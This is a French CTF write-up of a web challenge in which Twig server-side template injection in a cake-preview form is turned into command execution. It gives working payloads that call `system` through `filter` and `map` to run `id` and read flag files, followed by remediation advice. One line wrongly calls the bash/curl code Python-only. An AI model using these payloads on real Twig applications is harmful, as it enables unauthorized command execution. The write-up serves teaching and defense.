---
title: "HackTheWeb CTF 2026 : BakeTake (Web, SSTI)"
description: "Une injection de template Twig transformée en exécution de code à distance."
date: 2026-12-10 16:20:00 +0000
categories: [Writeups, HackTheWeb CTF 2026]
hidden: true
tags: [ctf, hacktheweb, web, ssti, twig, rce]
---

{% raw %}
## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [HackTheWeb CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / SSTI (Twig) vers RCE |
| **Difficulté** | Facile (100 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{907e5c0d12bddc31d6342c8cf91fb305}` |
| **Résolu par** | **0xR3v3ng3r** |

---

![BakeTake : aperçu](/assets/img/posts/hacktheweb/hacktheweb-baketake-01-brief.svg){: .shadow .rounded-10 }


### Server-Side Template Injection (Twig) - exécution de code

**Présentation.** BakeTake est une pâtisserie : on conçoit un gâteau, on saisit un message, et le
site affiche un aperçu « Your cake will say... ». Briefing : *« Take a close look at how it builds
that preview. »* - le message est inséré dans un **moteur de templates**.

**Reconnaissance.** Le formulaire de conception (`/order.php`) poste vers **`/preview.php`** avec
les champs `cake`, `size`, `flavor`, `occasion`, `message`. L'aperçu renvoie le message dans un
`<p class="cake-msg">Your cake will say: ...</p>`.

**Détection du SSTI.** On envoie des expressions de template :

```bash
t(){ curl -s "$BASE/preview.php" --data-urlencode "cake=round" --data-urlencode "size=S" \
      --data-urlencode "flavor=vanilla" --data-urlencode "occasion=b" \
      --data-urlencode "message=$1" | grep -oE 'cake will say:[^<]*'; }
t '{{7*7}}'       # Your cake will say: 49        <-- évaluation => SSTI
t '{{7*"7"}}'     # Your cake will say: 49        <-- 49 (et non 7777777)
```

`{{7*7}}` donne `49` : injection confirmée. Le discriminant `{{7*"7"}}` renvoie **49** (coercition
numérique de la chaîne `"7"`), ce qui écarte Jinja2 (qui donnerait `7777777`) et pointe vers
**Twig** (PHP).

**Analyse de la vulnérabilité.** Le serveur compile le `message` comme un template Twig au lieu de
le passer comme simple variable. Twig expose des filtres permettant d'appeler des fonctions PHP
(`map`, `filter`, `sort` avec un callback), ce qui mène à l'exécution de commandes.

**Exploitation (RCE).**

```bash
# Preuve d'exécution
t '{{["id"]|filter("system")|join}}'
# Your cake will say: uid=33(www-data) gid=33(www-data) groups=33(www-data)

# Lecture du flag
t '{{["cat /flag* /flag.txt 2>&1"]|map("system")|join}}'
# Your cake will say: WEBVERSE{...}
```

**Exploit.** Le code ci-dessus constitue l'exploit complet de ce challenge (bibliotheque standard de Python uniquement).

**Flag :** `WEBVERSE{907e5c0d12bddc31d6342c8cf91fb305}`

**Logique de la faille.** L'erreur fondamentale est de **construire** un template à partir d'une
entrée utilisateur, au lieu de **rendre** un template fixe auquel on passe l'entrée comme donnée.
En écrivant quelque chose comme `twig.render("Your cake will say: " + userMessage)`, le développeur
fait du contenu contrôlé par l'utilisateur du *code* exécuté par le moteur. Or un moteur de
templates serveur est un interpréteur quasi complet : une fois qu'on y injecte des expressions, on
peut atteindre, via les filtres et objets exposés, des primitives d'exécution de commandes - le
SSTI dégénère presque toujours en RCE.

**Remédiation.** Ne jamais concaténer d'entrée utilisateur dans la source d'un template. Le
template « Your cake will say: {{ message }} » doit être **fixe**, et `message` passé comme
**variable** du contexte de rendu (auto-échappement activé). Si de la mise en forme utilisateur est
réellement nécessaire, utiliser un environnement **sandboxé** de Twig (`SandboxExtension`) avec une
allowlist stricte de tags/filtres/fonctions, et jamais `system`, `map`, `filter`, etc. En défense
en profondeur : exécuter le service sous un utilisateur non privilégié, dans un conteneur sans accès
au fichier flag, et valider/longueur-limiter l'entrée.


![BakeTake : exécution](/assets/img/posts/hacktheweb/hacktheweb-baketake-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **0xR3v3ng3r***
{% endraw %}
